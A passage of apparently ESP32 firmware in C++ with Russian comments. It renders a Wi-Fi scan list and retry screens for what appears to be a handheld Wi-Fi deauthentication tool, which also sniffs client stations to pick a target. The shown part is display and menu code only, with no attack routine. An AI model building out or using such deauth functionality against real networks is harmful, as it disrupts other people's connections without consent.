  for (int i = 0; i < LIST_VISIBLE; i++) {
    int idx = scroll + i;
    if (idx >= apCount) break;
    int y = LIST_TOP + i * LIST_STEP;

    if (idx == wifiSelected) {
      spr.fillRect(0, y - 1, 158, LIST_STEP, TFT_WHITE);
      spr.setTextColor(TFT_BLACK, TFT_WHITE);
    } else {
      spr.setTextColor(TFT_WHITE, TFT_BLACK);
    }

    // Обрезка по ПИКСЕЛЯМ (fitText), скрытые сети — метка <hidden>
    char ssid[34];
    strlcpy(ssid, apSSIDBuf[idx][0] ? apSSIDBuf[idx] : "<hidden>", sizeof ssid);
    fitText(ssid, sizeof ssid, 110);
    spr.drawString(ssid, 4, y, 1);

    char rssiStr[8];
    snprintf(rssiStr, sizeof rssiStr, "%d", apRSSI[idx]);
    if (idx == wifiSelected) {
      spr.setTextColor(TFT_BLACK, TFT_WHITE);
    } else {
      spr.setTextColor(TFT_YELLOW, TFT_BLACK);
    }
    spr.drawString(rssiStr, 156 - spr.textWidth(rssiStr, 1), y, 1);
  }

  if (apCount > LIST_VISIBLE) {
    spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
    char info[12];
    snprintf(info, sizeof info, "%d/%d", wifiSelected + 1, apCount);
    spr.drawString(info, 128, 2, 1);
  }

  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("ENC=scroll BACK", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);
}

void handleWifiNav(int d) {
  if (apCount <= 0 || !d) return;  // guard: no networks (count==0 → clamp safety)
  // Длинные списки: clamp вместо wrap — перескок «последняя→первая»
  // телепортирует окно прокрутки и сбивает прицел.
  wifiSelected = clampIdx(wifiSelected, apCount, d);
  drawWifiResults();
}

// Обновление списка станций: перерисовка при появлении новых (sniffer CB
// заполняет массив асинхронно, из loop() рисуем по флагу)
static uint32_t lastStationDraw = 0;
// lastStationCount объявлен выше (forward-decl) — здесь используем без redefine
void tickStationScreen() {
  if (deauthStationCount != lastStationCount) {
    lastStationCount = deauthStationCount;
    deauthSelectedStation = constrain(deauthSelectedStation, 0, deauthStationCount - 1);
    drawStationList();
  }
  // Периодическая перерисовка (индикатор "sniffing", время)
  if (millis() - lastStationDraw > 1000) {
    lastStationDraw = millis();
    if (deauthStationCount == 0) drawStationList();
  }
}

// Три разных сообщения: таймаут, ошибка и «реально пусто» — не одно и то же.
// На всех трёх OK = повторить скан (scanEmpty=true).
void showNoNetworks() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(deauthScanMode ? "Deauth: target" : "WiFi Scan", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString(L("No networks","Net setey"), 30, 35, 2);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString(L("OK=retry BACK","OK=povtor BACK"), 40, 60, 1);
  spr.pushSprite(0, 0);
}

void showScanFailed() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("Scan", 2, 2, 1);
  spr.setTextColor(TFT_RED, TFT_BLACK);
  spr.drawString(L("Scan FAILED","SKAN FAIL"), 20, 35, 2);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString(L("OK=retry BACK","OK=povtor BACK"), 40, 60, 1);
  spr.pushSprite(0, 0);
}

void showScanTimeout() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("Scan", 2, 2, 1);
  spr.setTextColor(TFT_YELLOW, TFT_BLACK);
  spr.drawString(L("Timeout","Taymaut"), 30, 35, 2);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString(L("OK=retry BACK","OK=povtor BACK"), 40, 60, 1);
  spr.pushSprite(0, 0);
}
